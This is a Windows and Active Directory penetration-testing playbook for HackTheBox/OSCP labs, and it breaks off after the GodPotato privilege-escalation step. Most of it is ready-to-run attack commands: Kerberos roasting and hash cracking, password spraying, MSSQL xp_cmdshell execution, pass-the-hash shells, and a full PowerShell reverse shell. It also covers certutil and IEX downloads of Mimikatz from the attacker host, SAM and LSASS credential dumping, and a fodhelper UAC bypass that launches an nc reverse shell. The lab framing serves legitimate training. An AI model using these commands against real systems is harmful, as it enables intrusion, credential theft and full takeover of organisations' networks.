---
aliases:
  - Windows Master Playbook
  - Active Directory Playbook
  - HTB Windows Guide
  - Windows Oracle
tags:
  - htb
  - oscp
  - windows
  - activedirectory
  - methodology
  - runbook
  - cheatsheet
  - master
type: master-playbook
os: windows
version: 2.1
---

# 🪟 Windows & Active Directory Penetration Testing, Operational Oracle

> [!abstract] 🗺️ Operational Index, Windows & AD Kill Chain Map
> | Phase | Section | Operational Purpose | Key Action & Target | Quick Link |
> | :---: | :--- | :--- | :--- | :---: |
> | **`0`** | **Initial Setup & Workspace** | Environment preparation | Variables `$IP`/`$DOMAIN`/`$DC_IP`, `/etc/hosts`, NTP time sync | [[#0. Initial Setup & Workspace\|⚡ Setup]] |
> | **`1`** | **Network Recon & Nmap** | Windows port scanning | All-in-One TCP pipeline 65,535 + Deep Scan, Quick Scan, targeted UDP (53, 88, 123, 161, 389) | [[#1. Network Reconnaissance & Nmap Pipeline\|🔍 Recon]] |
> | **`2`** | **Service Triage (PentestPad)**| Windows/AD port matrix | Triage of 20+ ports (53, 88, 135, 139/445, 389, 1433, 3389, 5985, CertSrv) | [[#2. Service Triage & Windows Port Decision Matrix (PentestPad)\|🎯 Triage]] |
> | **`3`** | **Initial Access & Foothold** | Recon & Exploit | SMB anonymous, .NET decompile, Kerbrute, AS-REP, LDAP dump, MSSQL Linked | [[#3. Initial Access & Foothold (Standalone & Domain)\|🌐 Access]] |
> | **`4`** | **Shells, Access & NTLM** | Evil-WinRM & Impacket | Evil-WinRM (Password / Pass-the-Hash `-H`), PS reverse shells, psexec/wmiexec | [[#4. Shell Access, Remote Interaction & Pass-the-Hash\|🐚 Shells]] |
> | **`5`** | **File Transfer (Kali ↔ Win)** | Tool download | Certutil, PowerShell `iwr`/`DownloadFile`, Impacket SMB server | [[#5. File Transfer (Attacker ↔ Windows Target)\|📦 Transfer]] |
> | **`6`** | **Internal Enum & Credentials** | Credential extraction | `whoami /all`, SAM/SYSTEM registry, Winlogon, DPAPI, LAPS, Mimikatz, LSASS | [[#6. Internal Enumeration & Credential Hunting\|👤 Credentials]] |
> | **`7`** | **Local PrivEsc (Standalone)** | Escalation to SYSTEM | UAC Bypass (fodhelper), SeImpersonate (Potato Suite), Unquoted Paths, MSI | [[#7. Windows Local Privilege Escalation (Systematic Tiers)\|👑 PrivEsc]] |
> | **`8`** | **Active Directory Attacks** | Domain & Domain Admin | BloodHound, ADCS (ESC1/ESC8), RBCD, Shadow Creds, gMSA, GPO, DCSync/NTDS | [[#8. Active Directory Domain Escalation & Domain Dominance\|🏰 AD Attacks]] |
> | **`9`** | **Pivoting & Tunneling** | Reaching internal subnets | Chisel Windows, Ligolo-ng agent, Netsh portproxy, SOCKS5 | [[#9. Pivoting & Port Forwarding (Windows)\|🚇 Pivoting]] |
> | **`10`**| **Flags, Persistence & Report** | Validation and reporting | Capture `user.txt`/`root.txt`, SHA256 check, persistence | [[#10. Flags, Persistence & Reporting\|🚩 Flags]] |

---

## 🏷️ Variable Definitions & Shell Setup

Before starting any operation on Windows or Active Directory, export the environment variables in your terminal.

| Variable | Description | Example |
| :--- | :--- | :--- |
| **`$IP`** | Target IP address (synced with `htb <IP>`) | `10.129.100.50` |
| **`$DOMAIN`** | Full Active Directory domain name | `corp.local` or `support.htb` |
| **`$DC_IP`** | Domain Controller IP address | `10.129.100.50` |
| **`$USER`** | Identified username (e.g. a domain or local user) | `support_user`, `armando` |
| **`$PASS`** | Identified cleartext password | `Welcome2026!` |
| **`$HASH`** | NTLM Hash for Pass-the-Hash authentication | `aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0` |
| **`$TUN0`** | Your IP address on the HackTheBox VPN | `10.10.14.X` |
| **`$LPORT`** | Local port for a listener | `4444` |

```bash
# 1. Set the target IP (or use the automatic command: htb <IP>)
export IP="10.129.X.X"

# 2. Target domain and Domain Controller IP
export DOMAIN="target.htb"
export DC_IP="$IP"

# 3. Operational credentials
export USER="user"
export PASS="password"
export HASH="aad3b435b51404eeaad3b435b51404ee:XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"

# 4. Auto-detect VPN IP on tun0 interface and listener port
export TUN0=$(ip -4 addr show tun0 2>/dev/null | grep -oP '(?<=inet\s)\d+(\.\d+){3}')
export LPORT=4444
```

---

## 0. Initial Setup & Workspace

On Windows targets, and especially in Active Directory, correct DNS resolution and clock synchronization are **mandatory requirements** for Kerberos tickets to work properly.

```bash
# 1. Create the standard folder structure (just scans, files, exploits)
mkdir -p {scans,files,exploits} && cd scans

# 2. Set up local DNS resolution in /etc/hosts
echo "$IP $DOMAIN dc.$DOMAIN" | sudo tee -a /etc/hosts

# 3. Synchronize the system clock (MANDATORY FOR KERBEROS!)
# Kerberos rejects tickets if the clock skew exceeds 5 minutes:
sudo rdate -n -s $IP || sudo ntpdate $IP

# 4. Quick ICMP reachability test
ping -c 2 $IP
```

---

## 1. Network Reconnaissance & Nmap Pipeline

Run the scan to map every Windows and Active Directory service, saving all output under `scans/`.

### 1.1 All-in-One TCP Pipeline (65,535-Port Discovery + Targeted Deep Scan)
Scans all 65,535 ports at maximum speed, precisely extracts the **open** ports, and immediately launches the targeted deep scan (`-sC -sV`):
```bash
#- nmap -p- : scans all 65,535 TCP ports
#- --min-rate 5000 : sends at least 5000 packets per second (fast scan)
#- -Pn : skips host-discovery ping, treats the host as up (Windows often blocks ICMP)
#- awk ... /open/ : extracts only the open port numbers from the output
#- paste -sd, - : joins the ports into a comma-separated list
#- -sC : runs the default NSE scripts
#- -sV : detects version and service on each port
#- -oN scans/targeted.nmap : saves output in normal format to the file
ports=$(command nmap -p- --min-rate 5000 -Pn $IP | awk -F'/' '/^[0-9].*open/{print $1}' | paste -sd, -) && [ -n "$ports" ] && nmap -sC -sV -p$ports -Pn -oN scans/targeted.nmap $IP
```

### 1.2 Quick TCP Scan (Top 1000 Ports)
Optional quick scan on the most common ports for an immediate first look:
```bash
#- -sC : runs the default NSE scripts
#- -sV : detects version and service
#- -Pn : skips host-discovery ping
#- --min-rate 5000 : at least 5000 packets per second
#- -oN scans/initial.nmap : saves output in normal format
nmap -sC -sV -Pn --min-rate 5000 -oN scans/initial.nmap $IP
```

### 1.3 Targeted UDP Scan on Critical Windows Services
Fast, interactive UDP scan on key Domain / AD services:
```bash
#- sudo : the UDP scan (-sU) needs root to craft raw packets
#- -sU : UDP scan
#- -p 53,88,123,161,389 : key AD ports (DNS, Kerberos, NTP, SNMP, LDAP)
#- -Pn : skips host-discovery ping
#- -oN scans/udp.nmap : saves output in normal format
sudo nmap -sU -p 53,88,123,161,389 -Pn -oN scans/udp.nmap $IP
```

---

## 2. Service Triage & Windows Port Decision Matrix (PentestPad)

> [!tip]- 🧭 Oracle Table, Full Windows/AD Port & Service Matrix (Click to expand)
> | Port / Protocol | First Copy-Paste Command | Next Action / Immediate Check |
> | :--- | :--- | :--- |
> | **53 DNS** | `dig axfr @$IP $DOMAIN` · `adidnsdump -u $USER -p $PASS $DOMAIN` | Zone transfer or ADIDNS record dump to map every host in the domain |
> | **88 Kerberos** | `kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/top-usernames-shortlist.txt` | User enumeration without pre-auth, AS-REP Roasting, Kerberoasting |
> | **135 MSRPC** | `impacket-rpcdump $IP` · `rpcclient -U "" -N $IP` | Endpoint mapper, SID lookup, anonymous user/group enum |
> | **139/445 SMB** | `netexec smb $IP -u '' -p '' --shares` · `smbclient -L //$IP -N` | Null session, guest share, download executables/configs, test password spray |
> | **389/636/3268 LDAP** | `ldapsearch -x -H ldap://$IP -b "DC=target,DC=htb"` | Search user descriptions, LAPS, hardcoded passwords, BloodHound ingest |
> | **80/443 IIS / Web** | `whatweb http://$IP` · `curl -sI http://$IP/certsrv/` | IIS analysis, test ASP/ASPX upload, CertSrv endpoint for ADCS attacks |
> | **1433 MSSQL** | `impacket-mssqlclient $USER:$PASS@$IP -windows-auth` | Test `xp_cmdshell`, linked servers, capture NetNTLM hashes with Responder |
> | **3389 RDP** | `xfreerdp /v:$IP /u:$USER /p:$PASS /cert:ignore +clipboard` | Graphical RDP connection, test `/restrictedAdmin` for Pass-the-Hash |
> | **5985/5986 WinRM** | `evil-winrm -i $IP -u $USER -p $PASS` · `evil-winrm -i $IP -u $USER -H $HASH` | Immediate interactive remote shell with credentials or an NTLM hash |
> | **49152+ RPC High** | `impacket-rpcdump $IP -port <PORT>` | Dynamic RPC ports tied to system or third-party services |

---

### 2.1 Immediate Triage Commands for Key Windows Services

```bash
# --- SMB / SAMBA (Port 445 / 139) ---
# 1. Check OS version, domain name and SMB signing
#> First contact: with no credentials you already get domain name, OS build and whether SMB signing is required
#- netexec smb : SMB module of NetExec (formerly CrackMapExec)
#- $IP : target host
#- -u '' : empty username (null session)
#- -p '' : empty password
netexec smb $IP -u '' -p ''

# 2. List shares accessible without credentials (Null/Guest Session)
#> The null session often works even when guest is disabled: always try both tools
#- -u '' -p '' : null credentials (anonymous session)
#- --shares : lists shares and read/write permissions
#- smbclient -L //$IP -N : second opinion; -L lists shares, -N no password
netexec smb $IP -u '' -p '' --shares
smbclient -L //$IP -N

# 3. Recursive download of every file from an open share
#> Download the whole readable share in bulk: look for credentials in config files or backups found
#- -N : anonymous session without a password
#- -c "..." : runs the given commands non-interactively
#- prompt OFF / recurse ON / mget * : no confirmations, descend subfolders, download everything
smbclient //$IP/share -N -c "prompt OFF; recurse ON; mget *"

# --- RPC & NULL SESSION (Port 135 / 445) ---
# Anonymous rpcclient connection to enumerate users and groups:
#> MS-RPC often allows anonymous enumeration even when SMB denies it: get the domain's users and groups
#- rpcclient : MS-RPC client from the Samba suite
#- -U "" : empty username
#- -N : no password (null session)
#- -c "enumdomusers; querydominfo; enumdomgroups" : runs these RPC commands (users, domain info, groups)
rpcclient -U "" -N $IP -c "enumdomusers; querydominfo; enumdomgroups"

# SID lookup to confirm aliases and account names:
#> Confirms whether a username truly exists (e.g. a renamed Administrator) via SID resolution
#- -U "" -N : null session
#- -c "lookupnames ..." : resolves the given names to their SID (confirms they exist)
rpcclient -U "" -N $IP -c "lookupnames Administrator; lookupnames Guest"
```

```bash
# --- KERBEROS PRE-AUTH (Port 88) ---
# 1. Quick enumeration of valid usernames with no password using Kerbrute
#> With no credentials at all, Kerberos tells you if a username exists in the domain: build the user list for the next steps
#- kerbrute userenum : checks which usernames exist via Kerberos (pre-auth)
#- -d $DOMAIN : Active Directory domain
#- --dc $IP : IP of the Domain Controller to query
#- <wordlist> : list of usernames to try
#- -o scans/valid_users.txt : saves the valid users found
kerbrute userenum -d $DOMAIN --dc $IP /usr/share/seclists/Usernames/top-usernames-shortlist.txt -o scans/valid_users.txt

# 2. AS-REP Roasting (request a TGT for accounts with DONT_REQ_PREAUTH)
#> Users without pre-auth hand you a crackable hash with no credential at all: always try it against a valid user list
#- impacket-GetNPUsers $DOMAIN/ : looks for accounts without Kerberos pre-authentication
#- -usersfile scans/valid_users.txt : list of users to test
#- -dc-ip $IP : IP of the Domain Controller
#- -no-pass : no password needed (the point of AS-REP roasting)
#- -format hashcat : hash format ready for hashcat
#- -o scans/asrep_hashes.txt : saves the hashes obtained
impacket-GetNPUsers $DOMAIN/ -usersfile scans/valid_users.txt -dc-ip $IP -no-pass -format hashcat -o scans/asrep_hashes.txt

# 3. Hashcat cracking for AS-REP hashes ($krb5asrep$23$)
#> Crack the obtained AS-REP hash offline: if the user's password is weak you get valid domain credentials
#- hashcat : GPU-accelerated password cracker
#- -m 18200 : AS-REP hash mode ($krb5asrep$23$)
#- <hashfile> <wordlist> : hash file and dictionary (rockyou)
#- -r best66.rule : applies mutation rules to the dictionary words
#- -O : optimized kernel (faster, password-length limit)
hashcat -m 18200 scans/asrep_hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

```bash
# --- LDAP ENUMERATION (Port 389 / 636) ---
# 1. Dump basic Active Directory information
#> Gets the domain's base DN, needed for every subsequent LDAP query
#- ldapsearch : command-line LDAP client
#- -x : simple authentication (here anonymous)
#- -H ldap://$IP : LDAP server URL
#- -s base : search scope limited to the base entry (the rootDSE)
#- namingcontexts : requested attribute (reveals the domain's base DN)
ldapsearch -x -H ldap://$IP -s base namingcontexts

# 2. Search user descriptions containing credentials (e.g. 'password', 'pwd', 'init')
#> Admins often leave temporary passwords in a user's "description" field: a quick check that pays off
#- -b "DC=target,DC=htb" : base DN to search from
#- "(description=*)" : LDAP filter (users with a non-empty description)
#- description sAMAccountName : attributes to return
#- | grep -E '...' : filters output to show only description and username
ldapsearch -x -H ldap://$IP -b "DC=target,DC=htb" "(description=*)" description sAMAccountName | grep -E 'description|sAMAccountName'

# 3. Full dump with known credentials via windapsearch
#> With valid credentials, extracts a full picture of the domain (users, groups, computers) in one command
#- windapsearch : high-level LDAP/AD enumerator
#- -d $DOMAIN -u $USER -p $PASS : domain and valid credentials
#- --dc $IP : Domain Controller
#- -U : enumerate all domain users
#- -m : enumerate group members
windapsearch -d $DOMAIN -u $USER -p $PASS --dc $IP -U -m
```

---

## 3. Initial Access & Foothold (Standalone & Domain)

### 3.1 SMB Anonymous Looting & .NET Decompilation (`ilspycmd` / `dnSpy`)
Anonymous SMB shares often contain internal `.exe` binaries, config files or scripts:

```bash
# 1. Inspect and download executables from the share
#> Internal binaries on anonymous shares often hide credentials or logic worth reversing: download them
#- smbclient //$IP/support -N : anonymous connection (-N) to the 'support' share
#- -c "get UserInfo.exe files/UserInfo.exe" : downloads the remote file to the given local path
smbclient //$IP/support -N -c "get UserInfo.exe files/UserInfo.exe"

# 2. Decompile the .NET binary from the Linux command line with ilspycmd
#> Turns the .NET executable into readable C#: from there read hardcoded passwords, XOR keys and connections
#- ilspycmd : command-line .NET decompiler (ILSpy)
#- files/UserInfo.exe : .NET assembly to decompile
#- > files/UserInfo_decompiled.cs : redirects the produced C# to a file
ilspycmd files/UserInfo.exe > files/UserInfo_decompiled.cs

# 3. Search for encryption keys, XOR algorithms, hardcoded credentials or LDAP queries
#> Scan the decompiled code for secrets: passwords, LDAP connection strings, keys
#- grep -r : recursive search in files
#- -n : show the line number
#- -w : whole word
#- -i : case-insensitive
grep -rnwi "password" files/UserInfo_decompiled.cs
grep -rnwi "ldap" files/UserInfo_decompiled.cs
```

> [!example]- 💡 Real HTB Memo: Support (.NET Decompile, XOR Key & LDAP Query)
> On *Support*, the anonymous SMB share `support` contained the binary `UserInfo.exe`. Decompiling it with `ilspycmd` revealed a function that decrypted user `armando`'s LDAP password via a simple XOR with the string key `"armando"`. With the recovered credentials, it was possible to authenticate via LDAP and access the system through Evil-WinRM.

---

### 3.2 Kerberoasting (TGS Tickets with SPN)
If you hold any domain user's credentials, request TGS tickets for service accounts:
```bash
# 1. Extract Kerberoastable TGS hashes
#> With any domain user, request service account tickets: you walk away with offline-crackable hashes
#- impacket-GetUserSPNs $DOMAIN/$USER:$PASS : finds accounts with an SPN (service accounts)
#- -dc-ip $IP : IP of the Domain Controller
#- -request : actually requests the TGS tickets (not just the list)
#- -format hashcat : hash format ready for hashcat
#- -o scans/tgs_hashes.txt : saves the hashes obtained
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $IP -request -format hashcat -o scans/tgs_hashes.txt

# 2. Hashcat cracking for TGS hashes ($krb5tgs$23$)
#> Service accounts often use weak passwords: crack them offline (quiet, no traffic toward the DC)
#- -m 13100 : Kerberoast TGS hash mode ($krb5tgs$23$)
#- <hashfile> <wordlist> : hash file and dictionary
#- -r best66.rule : mutation rules
#- -O : optimized kernel (faster)
hashcat -m 13100 scans/tgs_hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

---

### 3.3 Domain Password Spraying
Test a single password against every discovered user (avoid the lockout policy by keeping intervals):
```bash
# Safe spraying via SMB
#> A single common password across every valid user: finds reuse without tripping brute-force lockouts
#- netexec smb $IP : NetExec SMB module on the target
#- -u scans/valid_users.txt : user list file (one single password → no lockout)
#- -p 'Welcome2026!' : the single password to spray
#- --continue-on-success : doesn't stop at the first hit, tries every user
netexec smb $IP -u scans/valid_users.txt -p 'Welcome2026!' --continue-on-success

# Spraying via WinRM
#> Same spraying but checks WinRM access: a [+] here means a direct evil-winrm shell
#- netexec winrm $IP : same spraying but against WinRM (port 5985)
#- -u/-p/--continue-on-success : as above; a [+] = direct WinRM access
netexec winrm $IP -u scans/valid_users.txt -p 'Welcome2026!' --continue-on-success
```

---

### 3.4 MS-SQL Exploitation, Linked Servers & RCE (`xp_cmdshell`)

```bash
# 1. Connect to the MSSQL database
#> Log into the MSSQL instance with the found credentials; -windows-auth for domain login instead of SQL auth
#- impacket-mssqlclient $USER:$PASS@$IP : MSSQL client, credentials@host
#- -windows-auth : use Windows/domain authentication instead of native SQL login
impacket-mssqlclient $USER:$PASS@$IP -windows-auth

# 2. Enable and run OS commands via xp_cmdshell:
#> Re-enable xp_cmdshell to run OS commands from the DB: the SQL service often runs as a privileged account → RCE
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami
SQL> xp_cmdshell powershell -enc <BASE64_PAYLOAD>

# 3. Capture a NetNTLM hash via SMB capture with Responder:
#> If xp_cmdshell is blocked: force the SQL server to authenticate to you and capture its NetNTLM hash
# On Kali: sudo responder -I tun0 -dw
# On MSSQL: SQL> xp_dirtree '\\10.10.14.X\share'
```

#### 3.4.1 MS-SQL Linked Servers & Cross-Database Execution
If the current SQL database has remote linked servers, you can run commands with the remote instance's privileges (often `sa` / `sysadmin`):

```bash
# 1. Automatic mapping of Linked Servers with NetExec:
#> Finds linked SQL servers: a link running as sysadmin opens RCE on the other, often more privileged, instance
#- netexec mssql $IP : NetExec MSSQL module
#- -u $USER -p $PASS : valid credentials
#- -M enum_links : module that enumerates the configured SQL linked servers
netexec mssql $IP -u $USER -p $PASS -M enum_links

# 2. Manual query inside impacket-mssqlclient:
#> List linked servers by hand if the automatic module doesn't show them all
SQL> SELECT srvname, isremote FROM master..sysservers;

# 3. Running commands through the link (OpenQuery or EXEC AT):
#> Run commands on the remote instance through the link, cascading xp_cmdshell re-enablement: pivot between databases
SQL> EXEC ('sp_configure ''show advanced options'', 1; RECONFIGURE;') AT [LINKED_SERVER];
SQL> EXEC ('sp_configure ''xp_cmdshell'', 1; RECONFIGURE;') AT [LINKED_SERVER];
SQL> EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER];
```

---

## 4. Shell Access, Remote Interaction & Pass-the-Hash

### 4.1 Evil-WinRM (The Primary Interactive Shell on Windows)
```bash
# 1. Access with cleartext password
#> The primary interactive shell on Windows: works if the user is in the "Remote Management Users" group
#- evil-winrm : interactive shell over WinRM (port 5985/5986)
#- -i $IP : target IP
#- -u $USER : username
#- -p $PASS : cleartext password
evil-winrm -i $IP -u $USER -p $PASS

# 2. Access with Pass-the-Hash (full NTLM hash or just the NT part)
#> Same access using the NTLM hash instead of the password: no cracking needed, the hash alone logs you in
#- -H $HASH : NTLM hash instead of the password (Pass-the-Hash)
evil-winrm -i $IP -u $USER -H $HASH

# 3. Access specifying a local PowerShell script directory (in-memory loading)
#> Mounts a local PS script folder in the session to load them into RAM (e.g. winPEAS/Mimikatz), avoiding the disk
#- -s /opt/privesc_scripts/ : folder of PS scripts to load into memory in the session
evil-winrm -i $IP -u $USER -p $PASS -s /opt/privesc_scripts/
# Inside the session you can run directly: Invoke-Mimikatz.ps1 or winPEAS.ps1
```

### 4.2 Impacket Remote Execution Suite
```bash
# --- PsExec (creates a temporary service as SYSTEM) ---
#> Immediate SYSTEM shell by creating a service: noisy (AV sees it) but powerful, also works with a hash
#- impacket-psexec $DOMAIN/$USER:$PASS@$IP : runs as SYSTEM, format domain/user:pass@host
#- -hashes :$HASH : Pass-the-Hash (NT part only, empty LM before the colon)
impacket-psexec $DOMAIN/$USER:$PASS@$IP
impacket-psexec -hashes :$HASH $DOMAIN/$USER@$IP

# --- WMIExec (stealthy, semi-interactive execution via WMI) ---
#> Stealthier than psexec: runs commands via WMI with no service creation and no disk writes
#- impacket-wmiexec ...@$IP : command execution via WMI (no service created)
#- -hashes :$HASH : Pass-the-Hash (NT hash only)
impacket-wmiexec $DOMAIN/$USER:$PASS@$IP
impacket-wmiexec -hashes :$HASH $DOMAIN/$USER@$IP

# --- SMBExec (execution via SMB Named Pipes) ---
#> Alternative via SMB named pipe when psexec/wmiexec are blocked or monitored
#- impacket-smbexec ...@$IP : execution via SMB named pipe (same credential format)
impacket-smbexec $DOMAIN/$USER:$PASS@$IP
```

### 4.3 PowerShell Reverse Shells & Base64 Wrapping
```bash
# 1. Generate a PowerShell reverse shell payload:
#> The classic PowerShell reverse shell snippet: opens a TCP connection to your listener and gives a shell
# $client = New-Object System.Net.Sockets.TCPClient('$TUN0',$LPORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()

# 2. Running the Base64 UTF-16LE payload:
#> Windows accepts payloads encoded with -enc (base64 UTF-16LE): handy to dodge quoting and command-line filters
#- powershell : PowerShell interpreter
#- -nop : NoProfile, doesn't load the user profile (faster and quieter)
#- -w hidden : WindowStyle Hidden, no visible window
#- -enc <BASE64> : runs the base64 UTF-16LE-encoded command
powershell -nop -w hidden -enc <BASE64_UTF16_STRING>
```

---

## 5. File Transfer (Attacker ↔ Windows Target)

### 5.1 Certutil & PowerShell WebClient
```powershell
# 1. Certutil (built into every Windows version):
#> Living-off-the-land: download a tool from your HTTP server using a binary already present on Windows
#- certutil : Windows certificate utility, abused to download files
#- -urlcache : operates on the URL cache (allows downloading from a URL)
#- -f : force (overwrite / ignore the cache)
#- -split : saves the downloaded content to a file
#- http://$TUN0/... winPEASany.exe : source URL and destination file name
certutil -urlcache -f -split http://$TUN0/winPEASany.exe winPEASany.exe

# 2. PowerShell Invoke-WebRequest / DownloadFile:
#> Download via PowerShell: iwr is the simplest, WebClient also works on older PS versions
#- iwr (Invoke-WebRequest) : downloads an HTTP resource
#- -uri http://$TUN0/... : source URL
#- -OutFile winPEAS.exe : name of the file saved locally
#- WebClient.DownloadFile(url, dest) : .NET alternative, works on old PowerShell too
iwr -uri http://$TUN0/winPEASany.exe -OutFile winPEAS.exe
(New-Object System.Net.WebClient).DownloadFile('http://' + $TUN0 + '/nc.exe', 'nc.exe')

# 3. Direct in-memory execution (without saving the file to disk):
#> Runs the script directly in RAM with no disk write: avoids the antivirus scanning the file
IEX(New-Object Net.WebClient).DownloadString('http://' + $TUN0 + '/Invoke-Mimikatz.ps1')
```

### 5.2 SMB Server on Kali (Direct Share)
```bash
# 1. On your Kali machine (start an SMB server with SMB2 support):
#> Mount an SMB share from your Kali box: convenient transfer when HTTP is filtered or you want to run via UNC
#- impacket-smbserver : starts an SMB server on your Kali box
#- share : name of the exposed share
#- files/ : local folder served as the share
#- -smb2support : enables SMB2/3 (required by modern Windows)
impacket-smbserver share files/ -smb2support

# 2. On the Windows target: run directly or copy the file:
#> From the target, call the files directly from your share via UNC path, without even copying them to disk
\\$TUN0\share\winPEASany.exe
copy \\$TUN0\share\nc.exe C:\Windows\Temp\nc.exe
```

---

## 6. Internal Enumeration & Credential Hunting

### 6.1 Identifying Privileges & User Context
```powershell
# Information about the current account and enabled privileges
#> The first command after a foothold: look for dangerous privileges (SeImpersonate, SeBackup) and the user's groups
#- whoami /all : shows the SID, groups and all privileges of the current token
#- whoami /priv : shows only the privilege list (enabled/disabled)
whoami /all
whoami /priv

# System, architecture and installed hotfix information
#> Exact version and installed patches: missing certain hotfixes enables known kernel exploits (e.g. potato/printnightmare)
#- systeminfo : prints OS version, build, architecture and the list of installed hotfixes (KBs)
systeminfo

# Local users and groups
#> Who the local admins and other users are: understand who's privileged and which accounts to target
#- net user : lists the local user accounts
#- net localgroup administrators : lists the members of the local Administrators group
net user
net localgroup administrators

# Network connections and locally listening ports
#> Ports listening only on localhost = unexposed internal services: candidates for port forwarding
#- netstat -a : shows all connections and listening ports
#- -n : addresses and ports in numeric form (no DNS resolution)
#- -o : shows the PID of the process owning each connection
#- findstr LISTENING : keeps only the ports in the listening state
netstat -ano | findstr LISTENING
```

### 6.2 Hunting Credentials in the Filesystem & Registry
```powershell
# 1. Credentials saved under Winlogon (Autologon in the Registry)
#> Autologon stores username and password in cleartext in the registry: easy and surprisingly common loot
#- reg query "...\Winlogon" : reads the autologon registry key
#- findstr /i "Default..." : filters (case-insensitive) the values with default user, password and domain
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" | findstr /i "DefaultUserName DefaultPassword DefaultDomainName"

# 2. Search for cleartext passwords in config files
#> Search for "password" in config files (web.config, .xml, .ini): developers leave them there often
#- findstr /s : recursive search through subfolders
#- /i : case-insensitive
#- password : the string to search; then the file patterns and folders to scan
findstr /si password *.xml *.ini *.txt *.config C:\inetpub\ C:\Users\

# 3. The user's PowerShell history (often contains commands with credentials)
#> PowerShell history records every command typed: it sometimes includes passwords passed in cleartext
#- (Get-PSReadLineOption).HistorySavePath : returns the path of the history file
#- Get-Content ...ConsoleHost_history.txt : reads the history saved to disk
type (Get-PSReadLineOption).HistorySavePath
Get-Content C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt

# 4. Unattended install credentials (Unattend.xml)
#> Automated install files contain the local admin password (in base64): decode it
#- type <file> : prints the contents of the install answer file
#- 2>$null : suppresses the error if the file does not exist
type C:\Windows\Panther\Unattend.xml 2>$null
type C:\Windows\Panther\Unattended.xml 2>$null

# 5. Dump the SAM and SYSTEM registry hives to extract local NTLM hashes:
#> Export the registry hives to extract local NTLM hashes offline (local admin → Pass-the-Hash)
#- reg save hklm\sam : saves the SAM hive (holds the NTLM hashes of local accounts)
#- reg save hklm\system : saves the SYSTEM hive (holds the boot key needed to decrypt the SAM)
reg save hklm\sam C:\Temp\sam.save
reg save hklm\system C:\Temp\system.save
# Then on Kali extract the hashes with: impacket-secretsdump -sam sam.save -system system.save LOCAL
```

### 6.3 Dumping In-Memory LSASS Credentials
```powershell
# Dump lsass.exe with procdump (without tripping Defender):
#> LSASS keeps logged-in users' hashes and cleartext passwords in memory: dumping it is the jackpot
#- procdump64.exe : signed Sysinternals tool (often not blocked by Defender)
#- -ma : creates a full memory dump of the process
#- lsass.exe : target process; then the path of the output .dmp file
procdump64.exe -ma lsass.exe C:\Temp\lsass.dmp

# Extract hashes and passwords from the dump (on Kali with pypykatz):
#> Analyze the LSASS dump offline to extract NTLM, cleartext passwords and Kerberos tickets for lateral movement
#- pypykatz lsa minidump : parses an LSASS minidump (Python reimplementation of mimikatz)
#- lsass.dmp : the dump file to parse
pypykatz lsa minidump lsass.dmp
```

---

## 7. Windows Local Privilege Escalation (Systematic Tiers)

```
[TIER 1: UAC Bypass (Medium Integrity -> High Integrity Token)]
  ↓
[TIER 2: Token Impersonation (SeImpersonate / SeAssignPrimary -> GodPotato, PrintSpoofer)]
  ↓
[TIER 3: Vulnerable Services (Unquoted Paths, Binary Permissions, Weak Service Permissions)]
  ↓
[TIER 4: Privileged MSI Installers (AlwaysInstallElevated)]
  ↓
[TIER 5: LAPS (Local Administrator Password Solution Extraction)]
  ↓
[TIER 6: Automated Enumeration (winPEAS Visual RED/YELLOW Triage)]
  ↓
[TIER 7: Kernel Exploits (SweetPotato, HiveNightmare, PrintNightmare)]
```

---

### Tier 1: UAC Bypass (Medium Integrity $\to$ High Integrity)

If the user belongs to the local `Administrators` group but operates with a filtered token (*Medium Mandatory Level*):

```powershell
# 1. Check the current token's integrity level:
#> If you're admin but at "Medium" integrity, your token is filtered: you need a UAC bypass to use full privileges
#- whoami /groups : lists the token's groups and integrity level (Mandatory Label)
#- findstr /i "Mandatory" : keeps the Mandatory Level line (Medium/High/System)
whoami /groups | findstr /i "Mandatory"

# 2. Native UAC bypass via fodhelper.exe (no GUI prompt):
#> fodhelper runs auto-elevated and reads this registry key: plant your command there and it runs at High Integrity
#- reg add ...\command /d "<payload>" : writes the command to run into the key fodhelper reads
#- /f : forces the write without asking for confirmation
#- /v DelegateExecute : creates the empty value required to trigger the hijack
#- fodhelper.exe : auto-elevated binary that runs the payload at High Integrity
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v "DelegateExecute" /f
fodhelper.exe

# 3. Clean up the registry keys after execution:
#> Remove the created key to avoid leaving obvious traces after getting the elevated shell
#- reg delete ...\command : deletes the registry key created for the bypass
#- /f : forces the deletion without asking for confirmation
reg delete "HKCU\Software\Classes\ms-settings\Shell\Open\command" /f
```

---

### Tier 2: Token Impersonation (`SeImpersonatePrivilege` $\to$ SYSTEM)

If `whoami /priv` shows `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` enabled (typical of service accounts like `iis apppool\...`, `network service`, `mssql$service`):

```powershell
# --- GODPOTATO (Universal from Windows Server 2012 to 2022 / Windows 10-11) ---
#> With SeImpersonatePrivilege (typical of service accounts) abuse token impersonation to become SYSTEM: the most universal
#- -cmd "<command>" : command to run as SYSTEM after stealing the token
.\GodPotato-NET4.exe -cmd "cmd.exe /c C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe"
